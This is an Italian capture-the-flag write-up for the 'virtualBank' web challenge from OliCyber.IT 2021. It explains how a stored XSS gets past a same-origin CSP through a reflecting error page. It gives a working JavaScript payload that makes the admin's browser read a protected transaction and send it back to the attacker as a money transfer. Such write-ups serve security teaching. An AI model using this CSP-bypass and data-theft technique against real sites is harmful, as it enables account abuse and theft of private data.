# virtualBank

**CTF:** OliCyber.IT Competizione Nazionale 2021  
**Categoria:** Web

## 📝 Contesto

Il sito, una volta loggati, permette di scambiare denaro virtuale attraverso transazioni che richiedono destinatario, importo e causale. È possibile vedere lo storico delle transazioni che vengono numerate a partire da 2 e inviare il link del proprio cv agli admin. La descrizione della challenge indica che la flag è nella causale della prima transazione, visibile però solo all'admin. 

## 🔍 Soluzione

Dobbiamo far si che l'admin ci comunichi il contenuto della causale della prima transazione, quindi proviamo inizialmente a trovare una reflected XSS.
Notiamo che a ostacolarci c'è la Content Security Policy `default-src 'self'` e questo non ci permette di scrivere script tag inline.

Provando a inviare una transazione a noi stessi notiamo che siamo riportati su una pagina di errore `/error/?msg=Non+puoi+inviare+soldi+a+te+stesso` dove il valore di `msg` viene riflesso nella pagina.
Proviamo quindi a inviare una transazione con causale `<script src='/error?msg=alert(1)'></script>` e notiamo che l'XSS funziona, riusciamo a bypassare la CSP dato che viene sfruttato come src la pagina di errore che appartiene allo stesso dominio (`self`).

Ora l'obiettivo è colpire l'admin con l'XSS, ricordiamo però che a causa della CSP non possiamo effettuare richieste su url esterni, quindi usare un webhook è da scartare.
Un'idea potrebbe essere quella di far si che l'admin ci invii una transazione e scriva la flag nella causale con il seguente payload

```javascript
fetch("http://virtualbank.challs.olicyber.it/history/1")
  .then((response)=>response.text())
  .then((response)=>{
  fetch("http://virtualbank.challs.olicyber.it/sendmoney", {
  method:"POST",
  headers: {
      "Content-Type": "application/x-www-form-urlencoded",
    },
  body: new URLSearchParams({
    "to":"USERNAME",
    "amount": 1,
    "description": response})
})})
```

quindi effettuiamo l'url-encoding del payload e inviamo una transazione con `<script src='/error?msg=PAYLOAD_URLENCODATO'></script>`, attenzione a usare gli apici doppi nel payload se si usano quelli singoli per racchiudere il `src` 

Notiamo che gli utenti possono accedere solo alle transazioni che li coinvolgono in entrata o in uscita, quindi inviamo il payload in una transazione all'admin e reportiamo l'url della transazione. Riceveremo quindi una transazione che ha la flag come causale
